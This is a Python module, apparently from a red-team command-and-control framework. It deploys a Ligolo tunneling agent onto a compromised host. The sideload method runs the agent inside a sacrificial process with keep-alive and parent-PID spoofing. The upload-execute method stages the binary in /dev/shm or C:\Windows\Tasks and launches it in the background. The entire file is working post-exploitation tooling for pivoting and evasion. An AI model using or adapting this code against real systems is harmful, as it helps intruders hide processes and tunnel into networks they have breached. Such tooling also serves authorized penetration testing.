"""
Callback operations: Ligolo agent deployment.

Supports execution methods:
- sideload: Sideload shared library/binary into sacrificial process with --keep-alive
- upload-execute: Upload binary to target then execute (for native EXEs like Go binaries)

Platform-aware: uses /dev/shm on Linux, C:\\Windows\\Tasks on Windows.
"""

from pathlib import Path

from .base import (
    BaseOperation, upload_overwrite, sideload_with_params,
    resolve_ppid, parse_process_params,
)


async def deploy_ligolo(op_id: str, session_id: str, params: dict):
    """Upload and execute a Ligolo agent on the target.

    Parameters (from action template):
        exec_method: "sideload" or "upload-execute"
        filepath: Path to the Ligolo agent file on the operator machine
        insecure: If truthy, adds --insecure to the agent arguments
        process: Sacrificial process path (for sideload)
        process_args: Arguments for the sacrificial process
        ppid: Parent PID or process name to spoof (for sideload)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    exec_method = params.get("exec_method", "sideload")
    filepath = params.get("filepath", "").strip()
    insecure = params.get("insecure", "")

    if not filepath:
        op.log("No agent filepath specified", level="error")
        return

    agent_path = Path(filepath)
    if not agent_path.exists():
        op.log(f"Agent file not found: {agent_path}", level="error")
        return

    # Build arguments list
    args_parts = []
    if insecure and insecure not in ("false", "0", "off"):
        args_parts.append("--insecure")

    agent_data = agent_path.read_bytes()
    op.log(f"Loaded agent ({len(agent_data)} bytes) from {agent_path.name}")

    # Detect platform from session OS
    session_os = (session.OS or "").lower()
    is_linux = "linux" in session_os

    # Parse process spoofing parameters
    proc = parse_process_params(params)

    if exec_method == "sideload":
        ppid = await resolve_ppid(session, proc["ppid"])
        proc_args_str = " ".join(proc["process_args"])
        op.log(f"Process config: {proc['process']} {proc_args_str} (PPID: {proc['ppid']} -> {ppid or 'none'})")

        arguments = " ".join(args_parts)
        op.log(f"[*] sideload --keep-alive -p {proc['process']} -- {agent_path.name} {arguments}".rstrip())
        try:
            result = await sideload_with_params(
                session,
                data=agent_data,
                process_name=proc["process"],
                arguments=arguments,
                entry_point="",
                kill=False,  # --keep-alive
                ppid=ppid,
                process_args=proc["process_args"],
            )
            stdout = result.Result if result.Result else ""
            if stdout:
                op.log(f"Sideload output: {stdout[:500]}")
            op.log("Ligolo agent launched via sideload (keep-alive)")
        except Exception as e:
            op.log(f"sideload failed: {e}", level="error")

    elif exec_method == "upload-execute":
        # Platform-aware upload directory
        if is_linux:
            remote_path = f"/dev/shm/{agent_path.name}"
        else:
            remote_path = f"C:\\Windows\\Tasks\\{agent_path.name}"

        op.log_cmd("upload", agent_path.name, dest=remote_path)
        try:
            await upload_overwrite(session, remote_path, agent_data)
            op.log(f"Uploaded {agent_path.name} to {remote_path}")
        except Exception as e:
            op.log(f"Upload failed: {e}", level="error")
            return

        if is_linux:
            # Make executable on Linux
            await session.execute("/bin/chmod", ["+x", remote_path], output=True)

        op.log_cmd("execute", remote_path, args_parts)
        try:
            await session.execute(remote_path, args_parts, output=False)
            op.log("Ligolo agent launched via upload-execute (backgrounded)")
        except Exception as e:
            op.log(f"Execution failed: {e}", level="error")

    else:
        op.log(f"Unknown execution method: {exec_method}", level="error")
